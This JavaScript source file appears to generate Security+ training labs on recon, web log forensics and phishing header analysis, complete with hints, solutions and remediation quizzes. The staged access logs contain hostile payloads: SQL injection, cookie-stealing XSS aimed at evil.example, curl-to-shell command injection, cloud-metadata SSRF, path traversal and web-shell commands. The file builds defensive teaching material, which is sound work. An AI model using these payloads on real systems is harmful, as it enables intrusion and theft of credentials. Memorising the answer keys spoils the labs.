/* ==========================================================================
   Domain 2.0 Threats, Vulnerabilities, and Mitigations — lab families
   A. Recon: unregistered hosts exposing insecure services (10)
   B. Web log forensics: application attacks (10)
   C. Phishing / BEC email header analysis (10)
   D. Wireless threats: rogue APs, evil twins, weak encryption (10)
   ========================================================================== */
(function () {
  const K = window.SECPLUS_KIT;

  /* ----------------------------------------------------------------------
     A. RECON
     ---------------------------------------------------------------------- */
  const RECON = [
    { org: 'Northwind Health', net: '10.40.12', rogue: 77, vendor: 'Raspberry Pi Trading', known: [[1, 'gw-clinic'], [10, 'pacs-01'], [11, 'pacs-02'], [20, 'ehr-app']],
      svc: { port: 23, name: 'telnet', ver: 'Linux telnetd', banner: 'Debian GNU/Linux 12\nnurse-kiosk login:', ask: 'cleartext remote shell' }, extra: [[80, 'http', 'nginx 1.22.1']],
      story: 'A kiosk appeared on the clinic VLAN after a vendor visit.', alt: 'SSH (22) with key-based auth', answerVer: 'Linux telnetd' },
    { org: 'Contoso Logistics', net: '10.22.5', rogue: 140, vendor: 'Zebra Technologies', known: [[1, 'gw-dc'], [15, 'wms-01'], [16, 'wms-02'], [30, 'print-01']],
      svc: { port: 21, name: 'ftp', ver: 'vsftpd 3.0.3', banner: '220 (vsFTPd 3.0.3)\nName (10.22.5.140:analyst): anonymous\n331 Please specify the password.\n230 Login successful. (anonymous access enabled)', ask: 'cleartext file-transfer service that allows anonymous login' }, extra: [[9100, 'jetdirect', '']],
      story: 'Warehouse staff installed a label server so scanners could upload files.', alt: 'SFTP/FTPS with named accounts', answerVer: 'vsftpd 3.0.3' },
    { org: 'Fabrikam Bank', net: '172.16.40', rogue: 9, vendor: 'Ubiquiti Inc', known: [[1, 'core-sw'], [5, 'atm-mgmt'], [6, 'atm-mgmt2'], [50, 'jump01']],
      svc: { port: 80, name: 'http', ver: 'lighttpd 1.4.45 (router admin)', banner: 'HTTP/1.1 200 OK\nServer: lighttpd/1.4.45\n\n<title>EdgeRouter Admin - Login</title> (served over plain HTTP)', ask: 'management web interface served without TLS' }, extra: [[22, 'ssh', 'Dropbear sshd 2019.78']],
      story: 'Branch IT added a "temporary" router to bypass a slow link.', alt: 'HTTPS-only management restricted to the management VLAN', answerVer: 'lighttpd 1.4.45' },
    { org: 'Tailspin Toys', net: '10.8.3', rogue: 210, vendor: 'Dell Inc', known: [[1, 'gw-office'], [10, 'dc01'], [11, 'dc02'], [25, 'files01']],
      svc: { port: 445, name: 'microsoft-ds', ver: 'Samba smbd 3.X - 4.X (SMBv1 enabled)', banner: 'nmap --script smb-protocols:\n|   dialects:\n|     NT LM 0.12 (SMBv1) [dangerous, but default]\n|     2.0.2\n|_    2.1', ask: 'file-sharing service still negotiating SMBv1', bannerCmd: 'nmap --script smb-protocols -p445' }, extra: [[139, 'netbios-ssn', 'Samba smbd']],
      story: 'An old NAS was re-racked in the office after a cleanup.', alt: 'SMBv3 only with signing/encryption, SMBv1 disabled', answerVer: 'Samba smbd 3.X - 4.X' },
    { org: 'Adatum Energy', net: '10.60.1', rogue: 33, vendor: 'VMware', known: [[1, 'gw-ot-dmz'], [10, 'hist-01'], [12, 'scada-web'], [40, 'patch-01']],
      svc: { port: 389, name: 'ldap', ver: 'OpenLDAP 2.4.X', banner: 'ldapsearch -x -H ldap://10.60.1.33 -s base\n# extended LDIF\nnamingContexts: dc=adatum,dc=local\nsupportedSASLMechanisms: PLAIN  (simple binds over cleartext permitted)', ask: 'directory service accepting simple binds in cleartext', bannerCmd: 'ldapsearch' }, extra: [[22, 'ssh', 'OpenSSH 8.9p1']],
      story: 'A contractor deployed a directory replica to speed up logins at a substation.', alt: 'LDAPS (636) or StartTLS with simple binds over cleartext disabled', answerVer: 'OpenLDAP 2.4.X' },
    { org: 'Litware Labs', net: '10.70.9', rogue: 88, vendor: 'Intel Corporate', known: [[1, 'gw-lab'], [20, 'build-01'], [21, 'build-02'], [30, 'artifact-01']],
      svc: { port: 3389, name: 'ms-wbt-server', ver: 'Microsoft Terminal Services (NLA disabled)', banner: 'nmap --script rdp-enum-encryption:\n|   Security layer\n|     CredSSP (NLA): NOT SUPPORTED\n|     RDSTLS: SUCCESS\n|_    Native RDP: SUCCESS', ask: 'remote desktop service without Network Level Authentication', bannerCmd: 'nmap --script rdp-enum-encryption -p3389' }, extra: [[5985, 'wsman', 'Microsoft HTTPAPI httpd 2.0']],
      story: 'A developer set up a personal Windows test box and opened RDP to the lab.', alt: 'RDP only through a gateway/bastion with NLA + MFA', answerVer: 'Microsoft Terminal Services' },
    { org: 'Proseware Insurance', net: '192.168.50', rogue: 61, vendor: 'Super Micro Computer', known: [[1, 'gw-hq'], [10, 'esx-01'], [11, 'esx-02'], [20, 'vcenter']],
      svc: { port: 5900, name: 'vnc', ver: 'VNC (protocol 3.8), security type None', banner: 'RFB 003.008\nSecurity types offered: [1] None  (no password required)', ask: 'remote-console service that requires no authentication' }, extra: [[623, 'ipmi', 'IPMI-2.0']],
      story: 'A new server\'s out-of-band console was cabled into the user VLAN by mistake.', alt: 'Isolated OOB management network with authenticated, encrypted consoles', answerVer: 'VNC (protocol 3.8)' },
    { org: 'Woodgrove Retail', net: '10.31.4', rogue: 19, vendor: 'Hewlett Packard', known: [[1, 'gw-store'], [5, 'pos-db'], [10, 'pos-01'], [11, 'pos-02']],
      svc: { port: 3306, name: 'mysql', ver: 'MySQL 5.5.62 (root with empty password)', banner: 'mysql -h 10.31.4.19 -u root\nWelcome to the MySQL monitor. Server version: 5.5.62\nmysql> (connected as root with an empty password)', ask: 'database port exposed with a default/empty administrator password', bannerCmd: 'mysql' }, extra: [[80, 'http', 'Apache 2.2.15']],
      story: 'A franchise loaded an "inventory sync" appliance supplied by a small vendor.', alt: 'Database bound to localhost/app tier only, strong unique creds, supported version', answerVer: 'MySQL 5.5.62' },
    { org: 'Wide World Importers', net: '10.90.2', rogue: 150, vendor: 'Amazon Technologies', known: [[1, 'gw-cloud-lz'], [10, 'api-01'], [11, 'api-02'], [40, 'bastion']],
      svc: { port: 6379, name: 'redis', ver: 'Redis key-value store 6.0.9 (protected-mode off)', banner: '$ redis-cli -h 10.90.2.150 INFO server\nredis_version:6.0.9\n$ redis-cli -h 10.90.2.150 CONFIG GET requirepass\n1) "requirepass"\n2) ""   (no authentication)', ask: 'in-memory datastore exposed with no authentication', bannerCmd: 'redis-cli' }, extra: [[22, 'ssh', 'OpenSSH 8.2p1']],
      story: 'Threat intel reports cryptominers abusing open caches; a cloud subnet scan is authorized.', alt: 'Bind to private interfaces, enable ACLs/requirepass and TLS, firewall 6379', answerVer: 'Redis key-value store 6.0.9' },
    { org: 'Trey Research', net: '10.55.7', rogue: 42, vendor: 'Dell Inc', known: [[1, 'gw-research'], [10, 'lims-app'], [11, 'lims-db'], [30, 'nas-01']],
      svc: { port: 9200, name: 'http', ver: 'Elasticsearch REST API 7.10.2 (security disabled)', banner: '$ curl http://10.55.7.42:9200/_cat/indices\ngreen open patients-2026   5 1 812233 0 1.2gb\ngreen open lab-results     5 1 4410290 0 6.8gb\n(no credentials were required)', ask: 'search API exposing indices without authentication', bannerCmd: 'curl' }, extra: [[5601, 'http', 'Kibana']],
      story: 'Data scientists stood up a search cluster for a study and forgot to enable security.', alt: 'Enable built-in security (TLS + authn/authz), restrict to the analytics subnet', answerVer: 'Elasticsearch REST API 7.10.2' },
  ];

  RECON.forEach((v, i) => {
    const r = K.rng(100 + i);
    const ip = v.net + '.' + v.rogue;
    const ipRe = K.esc(ip);
    const subnetRe = K.esc(v.net) + '\\.(0\\/24|\\*|1-254)';
    const mac = () => [0, 0, 0, 0, 0, 0].map(() => K.hex(r, 2).toUpperCase()).join(':');
    const hostsUp = v.known.map(([o, n]) => 'Nmap scan report for ' + n + ' (' + v.net + '.' + o + ')\nHost is up (0.00' + (10 + o) + 's latency).\nMAC Address: ' + mac() + ' (Cisco Systems)')
      .concat(['Nmap scan report for ' + ip + '\nHost is up (0.0031s latency).\nMAC Address: ' + mac() + ' (' + v.vendor + ')']);
    const ports = [[v.svc.port, v.svc.name, v.svc.ver]].concat(v.extra).sort((a, b) => a[0] - b[0]);
    const svLines = ports.map(([p, n, ver]) => (p + '/tcp').padEnd(9) + 'open  ' + n.padEnd(14) + ver).join('\n');
    const banner = v.svc.bannerCmd || null;
    const bannerRe = banner
      ? (banner === 'mysql' ? new RegExp('^mysql\\s+(?=.*-h\\s*' + ipRe + ')') : banner === 'redis-cli' ? new RegExp('^redis-cli\\s+(?=.*-h\\s+' + ipRe + ')') : banner === 'curl' ? new RegExp('^curl\\s+.*' + ipRe + ':' + v.svc.port) : banner === 'ldapsearch' ? new RegExp('^ldapsearch\\b.*' + ipRe) : new RegExp('^nmap\\s+(?=.*--script\\s+' + banner.split(' ')[2] + ')(?=.*' + ipRe + ')'))
      : new RegExp('^(nc|ncat|netcat|telnet)\\s+(-\\S+\\s+)*' + ipRe + '\\s+' + v.svc.port + '\\b');
    const bannerSol = banner
      ? (banner === 'mysql' ? 'mysql -h ' + ip + ' -u root' : banner === 'redis-cli' ? 'redis-cli -h ' + ip + ' INFO server' : banner === 'curl' ? 'curl http://' + ip + ':' + v.svc.port + '/_cat/indices' : banner === 'ldapsearch' ? 'ldapsearch -x -H ldap://' + ip + ' -s base' : banner + ' ' + ip)
      : 'nc ' + ip + ' ' + v.svc.port;
    const files = { 'assets.csv': 'ip,hostname,owner\n' + v.known.map(([o, n]) => v.net + '.' + o + ',' + n + ',IT').join('\n'), 'roe.txt': 'RULES OF ENGAGEMENT\nScope: ' + v.net + '.0/24\nAllowed: discovery, service/version detection, banner grabbing, unauthenticated read-only checks\nNot allowed: exploitation, credential guessing, data modification' };
    const objectives = [
      { id: 'o1', text: 'Discover live hosts on ' + v.net + '.0/24 with a ping sweep.', check: { cmd: new RegExp('^nmap\\s+(?=.*-sn)(?=.*' + subnetRe + ')') } },
      { id: 'o2', text: 'Compare with assets.csv and run a service/version scan on the unregistered host.', check: { cmd: new RegExp('^nmap\\s+(?=.*(-sV|-A))(?=.*' + ipRe + ')') } },
      { id: 'o3', text: 'Submit the TCP port of the ' + v.svc.ask + '.', check: { submit: new RegExp('^' + v.svc.port + '(\\/tcp)?$') } },
      { id: 'o4', text: 'Confirm the weakness with a read-only check (' + (banner ? banner.split(' ')[0] : 'banner grab') + ').', check: { cmd: bannerRe } },
    ];
    const solution = ['nmap -sn ' + v.net + '.0/24', 'cat assets.csv', 'nmap -sV ' + ip, 'submit ' + v.svc.port, bannerSol];
    if (i >= 7) {
      objectives.push({ id: 'o5', text: 'Submit the product/version string nmap reported for that port (as shown).', check: { submit: new RegExp('^' + K.esc(v.answerVer) + '.*$', 'i') } });
      solution.push('submit ' + v.answerVer);
    }
    const rem = K.choice('r1', 'What is the BEST remediation for the ' + v.svc.name + ' exposure on ' + ip + '?',
      'Register the asset, then replace/lock down the service: ' + v.alt,
      ['Leave it running and change the hostname so it is harder to find', 'Block ICMP so the host no longer answers ping sweeps', 'Schedule a full antivirus scan of the host and close the ticket'],
      'Unregistered assets with insecure services are classic attack surface. Asset management plus secure protocols (' + v.alt + ') and least-functionality configuration remove the exposure. Blocking ping or renaming is obscurity; AV does not fix a misconfigured service.', (i + 1) % 4);
    objectives.push({ id: 'o6', text: 'Pick the remediation in the Remediation panel.', check: { choice: 'r1' } });
    solution.push('rem:r1:' + rem.correct);
    K.add({
      title: 'Recon: Unregistered ' + v.svc.name.toUpperCase() + ' Service at ' + v.org,
      domain: 2, difficulty: K.diff(i), estMinutes: 10 + (i % 3) * 3,
      tags: ['nmap', 'discovery', v.svc.name, 'asset management'],
      scenario: v.org + ': ' + v.story + ' You hold signed Rules of Engagement for ' + v.net + '.0/24. Find the host that is not in the asset inventory, fingerprint it, and confirm the insecure service without exploiting it.',
      topology: '  [ scanner VLAN ] ──> fw ──> ' + v.net + '.0/24\n' + v.known.map(([o, n]) => '      .' + o + '  ' + n).join('\n') + '\n      .???  (not in assets.csv)',
      prompt: 'analyst@kali:~$',
      files,
      commands: [
        { match: new RegExp('^nmap\\s+(?=.*-sn)(?=.*' + subnetRe + ')'), output: 'Starting Nmap 7.94SVN ( https://nmap.org )\n' + hostsUp.join('\n') + '\nNmap done: 256 IP addresses (' + hostsUp.length + ' hosts up) scanned in 2.' + (10 + i) + ' seconds' },
        { match: new RegExp('^nmap\\s+(?=.*(-sV|-A))(?=.*' + ipRe + ')(?!.*--script)'), output: 'Starting Nmap 7.94SVN ( https://nmap.org )\nNmap scan report for ' + ip + '\nHost is up (0.0030s latency).\nNot shown: ' + (1000 - ports.length) + ' closed tcp ports (reset)\nPORT     STATE SERVICE       VERSION\n' + svLines + '\nMAC Address: (' + v.vendor + ')\nNmap done: 1 IP address (1 host up) scanned in 12.4 seconds' },
        { match: bannerRe, output: banner ? v.svc.banner : 'Trying ' + ip + '...\nConnected to ' + ip + '.\n' + v.svc.banner + '\n^C' },
        { match: new RegExp('^nmap\\s+.*' + ipRe), output: 'Nmap scan report for ' + ip + '\nPORT     STATE SERVICE\n' + ports.map(([p, n]) => (p + '/tcp').padEnd(9) + 'open  ' + n).join('\n') + '\n(tip: add -sV for versions)' },
        { match: new RegExp('^nmap\\s+.*' + K.esc(v.net) + '\\.(' + v.known.map((k) => k[0]).join('|') + ')\\b'), output: 'Registered asset: services match the approved baseline (no drift).' },
        { match: /^ls(\s+-\S+)*\s*$/, output: K.lsOut(files) },
      ],
      objectives,
      remediation: [rem],
      hints: ['nmap -sn ' + v.net + '.0/24 then compare with cat assets.csv', 'The unknown host is ' + ip + '. Run: nmap -sV ' + ip, 'Port ' + v.svc.port + '. Confirm with: ' + bannerSol],
      solution,
      debrief: 'You detected an unmanaged asset and an insecure service (' + v.svc.name + '/' + v.svc.port + '). Exam tie-ins: asset inventory, secure protocols, default credentials, unnecessary services, and authorized scanning under Rules of Engagement.',
    });
  });

  /* ----------------------------------------------------------------------
     B. WEB LOG FORENSICS
     ---------------------------------------------------------------------- */
  const UA = { ff: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0', mac: 'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_1) AppleWebKit/605.1.15 Safari/605.1.15', curl: 'curl/8.5.0', py: 'python-requests/2.31.0' };
  function webNoise(r, n, host) {
    const ips = ['203.0.113.10', '203.0.113.66', '198.51.100.140', '192.0.2.201', '10.0.4.12'];
    const paths = ['/', '/index.php', '/products.php?id=12', '/cart.php', '/login', '/static/app.js', '/search.php?q=boots', '/health', '/about'];
    const out = [];
    for (let k = 0; k < n; k++) {
      const ip = K.pick(r, ips);
      const p = K.pick(r, paths);
      out.push({ t: 8 * 3600 + Math.floor(r() * 4 * 3600), line: (t) => ip + ' - - [01/Dec/2026:' + K.hms(t) + ' +0000] "GET ' + p + ' HTTP/1.1" 200 ' + (1000 + Math.floor(r() * 9000)) + ' "-" "' + (ip === '10.0.4.12' ? 'kube-probe/1.29' : K.pick(r, [UA.ff, UA.mac])) + '"' });
    }
    return out;
  }
  const WEB = [
    { org: 'Tailspin Toys', type: 'SQL injection', ans: /^(sqli|sql injection|sql)$/i, ansText: 'SQL injection', ip: '198.51.100.23', param: 'id', grep: 'union', tool: 'sqlmap',
      attack: ['GET /products.php?id=12%27 HTTP/1.1" 500 312', 'GET /products.php?id=12%20AND%201%3D1 HTTP/1.1" 200 6120', 'GET /products.php?id=-1%20UNION%20SELECT%201,username,password,4%20FROM%20users-- HTTP/1.1" 200 482113'], ua: 'sqlmap/1.8.2#stable (https://sqlmap.org)',
      fix: 'Parameterized queries (prepared statements) with allow-list validation of id', bad: ['Hide database error messages only', 'Block the attacker IP and close the ticket', 'Encrypt the users table at rest'] },
    { org: 'Woodgrove Retail', type: 'SQL injection (authentication bypass)', ans: /^(sqli|sql injection|sql|auth(entication)? bypass)$/i, ansText: 'SQL injection', ip: '45.155.205.17', param: 'username', grep: 'OR', tool: null,
      attack: ['POST /login HTTP/1.1" 401 210', 'GET /login?username=admin%27%20OR%20%271%27%3D%271%27--&password=x HTTP/1.1" 302 0', 'GET /admin/dashboard HTTP/1.1" 200 15520'], ua: UA.ff,
      fix: 'Parameterized login query, generic error handling and MFA on admin accounts', bad: ['Lengthen the admin password', 'Rename /admin to /adm1n', 'Move the login page to a different port'] },
    { org: 'Litware Labs', type: 'Reflected XSS', ans: /^((reflected )?xss|(reflected )?cross[- ]site scripting)$/i, ansText: 'Reflected XSS', ip: '192.0.2.88', param: 'q', grep: 'script', tool: null,
      attack: ['GET /search.php?q=%3Cscript%3Efetch(%27https://evil.example/c?%27%2Bdocument.cookie)%3C/script%3E HTTP/1.1" 200 4502', 'GET /search.php?q=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E HTTP/1.1" 200 4480'], ua: UA.mac,
      fix: 'Context-aware output encoding, input validation, HttpOnly cookies and a Content Security Policy', bad: ['Use HTTPS so scripts cannot run', 'Store sessions in localStorage instead of cookies', 'Disable the search feature permanently'] },
    { org: 'Contoso Logistics', type: 'Directory traversal', ans: /^((directory|path) traversal|dot[- ]dot[- ]slash)$/i, ansText: 'Directory traversal', ip: '185.220.100.240', param: 'file', grep: '\\.\\./', tool: null,
      attack: ['GET /download.php?file=invoice-1001.pdf HTTP/1.1" 200 88211', 'GET /download.php?file=../../../../etc/passwd HTTP/1.1" 200 2847', 'GET /download.php?file=..%2F..%2F..%2F..%2Fvar%2Fwww%2F.env HTTP/1.1" 200 611'], ua: UA.curl,
      fix: 'Map downloads to IDs (indirect references), canonicalize paths and confine reads to the documents directory', bad: ['Block the string "../" only', 'Make /etc/passwd unreadable', 'Rename download.php'] },
    { org: 'Adatum Energy', type: 'Command injection', ans: /^((os )?command injection|rce|remote code execution)$/i, ansText: 'Command injection', ip: '91.92.249.30', param: 'host', grep: '%3B|;', tool: null,
      attack: ['GET /tools/ping.php?host=10.0.0.1 HTTP/1.1" 200 412', 'GET /tools/ping.php?host=10.0.0.1%3Bid HTTP/1.1" 200 470', 'GET /tools/ping.php?host=10.0.0.1%3Bcurl%20http://91.92.249.30/x.sh%7Csh HTTP/1.1" 200 455'], ua: UA.py,
      fix: 'Never pass input to a shell: use a library call with an allow-listed IP format, and run the app with least privilege', bad: ['Strip the word "curl" from input', 'Add a CAPTCHA to the ping tool', 'Log the commands to a SIEM only'] },
    { org: 'Wide World Importers', type: 'SSRF', ans: /^(ssrf|server[- ]side request forgery)$/i, ansText: 'SSRF', ip: '203.0.113.200', param: 'url', grep: '169\\.254', tool: null,
      attack: ['GET /preview?url=https://example.com/logo.png HTTP/1.1" 200 12034', 'GET /preview?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ HTTP/1.1" 200 21', 'GET /preview?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/web-role HTTP/1.1" 200 1311'], ua: UA.curl,
      fix: 'Allow-list destination hosts, block link-local/internal ranges, and enforce IMDSv2 on cloud instances', bad: ['Only allow https:// URLs', 'Increase the preview timeout', 'Rotate the TLS certificate'] },
    { org: 'Proseware Insurance', type: 'Web shell upload', ans: /^(web ?shell|webshell upload|unrestricted file upload|file upload)$/i, ansText: 'Web shell', ip: '5.188.10.76', param: 'cmd', grep: 'uploads', tool: null,
      attack: ['POST /claims/upload.php HTTP/1.1" 200 88', 'GET /uploads/receipt.php HTTP/1.1" 200 12', 'GET /uploads/receipt.php?cmd=whoami HTTP/1.1" 200 9', 'GET /uploads/receipt.php?cmd=cat%20/etc/hosts HTTP/1.1" 200 331'], ua: UA.ff,
      fix: 'Validate file type by content, store uploads outside the web root with no execute permission, and rename files server-side', bad: ['Check only the file extension in JavaScript', 'Increase the upload size limit', 'Allow .php uploads from logged-in users only'] },
    { org: 'Fabrikam Bank', type: 'Directory brute force (reconnaissance)', ans: /^((forced )?browsing|directory (brute[- ]?forc(e|ing)|enumeration)|content discovery|recon(naissance)?)$/i, ansText: 'Directory enumeration', ip: '45.95.147.12', param: 'none', grep: ' 404 ', tool: 'gobuster',
      attack: ['GET /admin HTTP/1.1" 404 196', 'GET /backup HTTP/1.1" 404 196', 'GET /.git/HEAD HTTP/1.1" 200 23', 'GET /old HTTP/1.1" 404 196', 'GET /config.bak HTTP/1.1" 200 1840', 'GET /phpmyadmin HTTP/1.1" 404 196'], ua: 'gobuster/3.6',
      fix: 'Remove exposed .git and backup files from the web root, and rate-limit/alert on 404 floods', bad: ['Return 200 for every URL', 'Rename the web server banner', 'Disable logging of 404 responses'] },
    { org: 'Trey Research', type: 'Local file inclusion', ans: /^(lfi|local file inclusion|file inclusion)$/i, ansText: 'LFI', ip: '146.70.199.5', param: 'page', grep: 'php://', tool: null,
      attack: ['GET /index.php?page=about HTTP/1.1" 200 5120', 'GET /index.php?page=php://filter/convert.base64-encode/resource=config HTTP/1.1" 200 2280', 'GET /index.php?page=php://filter/convert.base64-encode/resource=../../../../etc/passwd HTTP/1.1" 200 3802'], ua: UA.py,
      fix: 'Map page names to a fixed allow-list of templates and disable dangerous stream wrappers (allow_url_include off)', bad: ['URL-decode the parameter twice', 'Add .php to every include automatically', 'Store config.php in a different folder'] },
    { org: 'Northwind Health', type: 'Stored XSS', ans: /^((stored|persistent) xss|(stored|persistent) cross[- ]site scripting)$/i, ansText: 'Stored XSS', ip: '193.42.33.9', param: 'comment', grep: 'onerror|script', tool: null,
      attack: ['POST /feedback HTTP/1.1" 302 0', 'GET /feedback/view?id=9917 HTTP/1.1" 200 2210', 'GET /static/x.gif?c=session%3Deyj0eXAiOiJKV1Qi HTTP/1.1" 404 196'], ua: UA.ff,
      extraFile: { 'feedback_db.txt': 'id=9915 rating=5 comment="Great service"\nid=9916 rating=4 comment="Parking was hard to find"\nid=9917 rating=1 comment="<img src=x onerror=\'new Image().src=\\"/static/x.gif?c=\\"+document.cookie\'>"\nid=9918 rating=5 comment="Friendly nurses"' },
      fix: 'Encode output when rendering stored content, sanitize rich text with an allow-list library, set HttpOnly cookies and a CSP', bad: ['Validate the comment length only', 'Delete the feedback page', 'Ask staff not to open feedback'] },
  ];
  WEB.forEach((v, i) => {
    const r = K.rng(300 + i);
    const ev = webNoise(r, 8 + (i % 4) * 2);
    const start = 11 * 3600 + 40 * 60 + i * 13;
    v.attack.forEach((a, k) => ev.push({ t: start + k * 7, line: (t) => v.ip + ' - - [01/Dec/2026:' + K.hms(t) + ' +0000] "' + a + ' "-" "' + v.ua + '"' }));
    ev.sort((a, b) => a.t - b.t);
    const files = Object.assign({ 'access.log': ev.map((e) => e.line(e.t)).join('\n') }, v.extraFile || {});
    const objectives = [
      { id: 'o1', text: 'Search access.log for the attack indicator with grep.', check: { cmd: /^(grep|egrep|cat|awk)\b.*(access\.log|\|)/ } },
      { id: 'o2', text: 'Submit the attacker\'s IP address.', check: { submit: K.exact(v.ip) } },
      { id: 'o3', text: 'Submit the attack type.', check: { submit: v.ans } },
    ];
    const solution = ['grep -E -i "' + v.grep + '" access.log', 'submit ' + v.ip, 'submit ' + v.ansText];
    if (v.param !== 'none') {
      objectives.push({ id: 'o4', text: 'Submit the name of the vulnerable parameter.', check: { submit: K.exact(v.param) } });
      solution.push('submit ' + v.param);
    }
    if (v.tool) {
      objectives.push({ id: 'o5', text: 'Submit the tool named in the User-Agent.', check: { submit: new RegExp('^' + v.tool + '(\\/[\\d.]+)?$', 'i') } });
      solution.push('submit ' + v.tool);
    }
    if (v.extraFile) {
      objectives.push({ id: 'o7', text: 'Find the stored payload in feedback_db.txt and submit its record id.', check: { submit: /^(id=)?9917$/ } });
      solution.push('grep onerror feedback_db.txt', 'submit 9917');
    }
    if (i >= 7 && !v.extraFile) {
      const n = v.attack.length;
      objectives.push({ id: 'o8', text: 'Submit how many requests the attacker IP made in total.', check: { submit: new RegExp('^' + n + '$') } });
      solution.push('grep -c "' + v.ip + '" access.log', 'submit ' + n);
    }
    const rem = K.choice('r1', 'Which control MOST directly fixes the ' + v.ansText + ' weakness?', v.fix, v.bad, 'Fix the root cause in code/configuration (' + v.fix + '). Compensating controls such as a WAF, IP blocks or hiding errors help with detection but are bypassable.', i % 4);
    objectives.push({ id: 'o6', text: 'Choose the primary fix in the Remediation panel.', check: { choice: 'r1' } });
    solution.push('rem:r1:' + rem.correct);
    K.add({
      title: 'Web Forensics: ' + v.ansText + ' at ' + v.org,
      domain: 2, difficulty: K.diff(i), estMinutes: 12 + (i % 3) * 3,
      tags: ['grep', 'access.log', v.ansText, 'OWASP'],
      scenario: v.org + ' noticed suspicious behaviour on a public web application. The Apache access log covering the window has been staged. Hunt for the attack, attribute it, identify the weak parameter and choose the code-level fix.',
      topology: '  Internet ──> [ CDN/WAF (log-only) ] ──> web01 (Apache + PHP) ──> db01\n  Evidence: ~/case/access.log' + (v.extraFile ? ', feedback_db.txt' : ''),
      prompt: 'analyst@soc-ws:~/case$',
      files,
      commands: [{ match: /^ls(\s+-\S+)*\s*$/, output: K.lsOut(files) }],
      objectives,
      remediation: [rem],
      hints: ['grep -i "' + v.grep.replace(/\\/g, '') + '" access.log  (URL-encoding: %27 = \', %20 = space, %3C = <)', 'All malicious lines share one source IP; the parameter is the key before "=" in the query string.', 'Answers: ' + v.ip + ', ' + v.ansText + (v.param !== 'none' ? ', ' + v.param : '') + (v.tool ? ', ' + v.tool : '') + '.'],
      solution,
      debrief: 'Attack identified: ' + v.ansText + ' from ' + v.ip + '. Exam tie-ins: application attacks (injection, XSS, traversal, SSRF, file upload), indicators in web logs, secure coding (input validation, output encoding, parameterization) vs compensating controls (WAF).',
    });
  });

  /* ----------------------------------------------------------------------
     C. PHISHING / BEC HEADER ANALYSIS
     ---------------------------------------------------------------------- */
  const PHISH = [
    { org: 'Fabrikam Bank', real: 'fabrikam-bank.com', fake: 'fabrikam-bnak.com', display: 'Elena Ruiz (CFO)', subj: 'Urgent wire before 3pm - confidential', ip: '185.234.218.44', lure: 'BEC wire-transfer request', dmarc: 'none', link: null, spf: 'fail', dkim: 'none' },
    { org: 'Contoso Logistics', real: 'contoso-logistics.com', fake: 'contoso-logistics.co', display: 'Accounts Payable', subj: 'Updated bank details for invoice INV-88213', ip: '91.215.85.12', lure: 'vendor invoice redirection', dmarc: 'quarantine', link: null, spf: 'fail', dkim: 'fail' },
    { org: 'Northwind Health', real: 'northwind-health.org', fake: 'northwind-heaIth.org', display: 'IT Service Desk', subj: 'Action required: Mailbox storage 99% full', ip: '45.137.21.88', lure: 'credential harvesting', dmarc: 'none', link: 'https://northwind-heaIth.org/owa/login', spf: 'softfail', dkim: 'none' },
    { org: 'Woodgrove Retail', real: 'woodgrove.shop', fake: 'woodgrove-hr.com', display: 'HR Payroll', subj: 'Your December payslip is ready', ip: '194.26.29.101', lure: 'payroll diversion', dmarc: 'none', link: 'https://woodgrove-hr.com/payroll/update', spf: 'pass', dkim: 'none', note: 'SPF passes for the attacker\'s own domain, which is why the From domain matters.' },
    { org: 'Litware Labs', real: 'litware.io', fake: 'litware-io.sharepoint-docs.net', display: 'Litware via SharePoint', subj: 'M. Chen shared "Q4 Board Deck.pdf" with you', ip: '23.94.52.7', lure: 'fake file-share notification', dmarc: 'reject', link: 'https://litware-io.sharepoint-docs.net/view', spf: 'fail', dkim: 'none' },
    { org: 'Adatum Energy', real: 'adatum-energy.net', fake: 'adatum-energy.net.verify-login.top', display: 'Microsoft 365 Security', subj: 'Unusual sign-in activity detected', ip: '103.145.13.90', lure: 'MFA fatigue / credential harvesting', dmarc: 'quarantine', link: 'https://adatum-energy.net.verify-login.top/mfa', spf: 'fail', dkim: 'fail' },
    { org: 'Tailspin Toys', real: 'tailspintoys.com', fake: 'tailspintoys.com', display: 'Tailspin CEO', subj: 'Gift cards for the team - keep it a surprise', ip: '77.91.124.30', lure: 'gift-card BEC with spoofed From', dmarc: 'none', link: null, spf: 'fail', dkim: 'none', spoof: true },
    { org: 'Proseware Insurance', real: 'proseware.co', fake: 'prosevvare.co', display: 'Claims Department', subj: 'Claim #44213 documents attached', ip: '212.193.30.21', lure: 'malicious attachment (HTML smuggling)', dmarc: 'none', link: null, attach: 'Claim_44213.html', spf: 'fail', dkim: 'none' },
    { org: 'Wide World Importers', real: 'wwimporters.com', fake: 'wwimporters.com', display: 'Shipping Partner - Northgate Freight', subj: 'RE: Container MSKU 812233 customs fee', ip: '41.216.183.50', lure: 'thread hijack from compromised vendor', dmarc: 'reject', link: 'https://northgatefreight-pay.com/fee', spf: 'pass', dkim: 'pass', vendor: 'northgatefreight.com' },
    { org: 'Trey Research', real: 'treyresearch.net', fake: 'treyresearch-grants.org', display: 'NIH Grants Office', subj: 'Grant R01-55821 award letter - sign by Friday', ip: '146.0.77.60', lure: 'DocuSign-style e-signature lure', dmarc: 'none', link: 'https://treyresearch-grants.org/docusign', spf: 'pass', dkim: 'pass' },
  ];
  PHISH.forEach((v, i) => {
    const fromDomain = v.vendor || v.fake;
    const fromAddr = (v.spoof ? 'ceo@' + v.real : (v.vendor ? 'ops@' + v.vendor : 'notice@' + v.fake));
    const replyTo = v.vendor ? 'ops.northgate@protonmail.com' : v.spoof ? 'ceo.office.private@gmail.com' : 'notice@' + v.fake;
    const headers = [
      'Return-Path: <bounce-' + (4000 + i) + '@' + (v.spoof ? 'mailer-' + i + '.ru' : fromDomain) + '>',
      'Received: from mx1.' + v.real + ' (mx1.' + v.real + ' [10.0.1.25]) by exch01.' + v.real + '; Tue, 1 Dec 2026 09:4' + i + ':12 +0000',
      'Received: from mail.' + (v.spoof ? 'mailer-' + i + '.ru' : fromDomain) + ' (unknown [' + v.ip + ']) by mx1.' + v.real + ' with ESMTPS id 4Q' + i + 'xZ; Tue, 1 Dec 2026 09:4' + i + ':10 +0000',
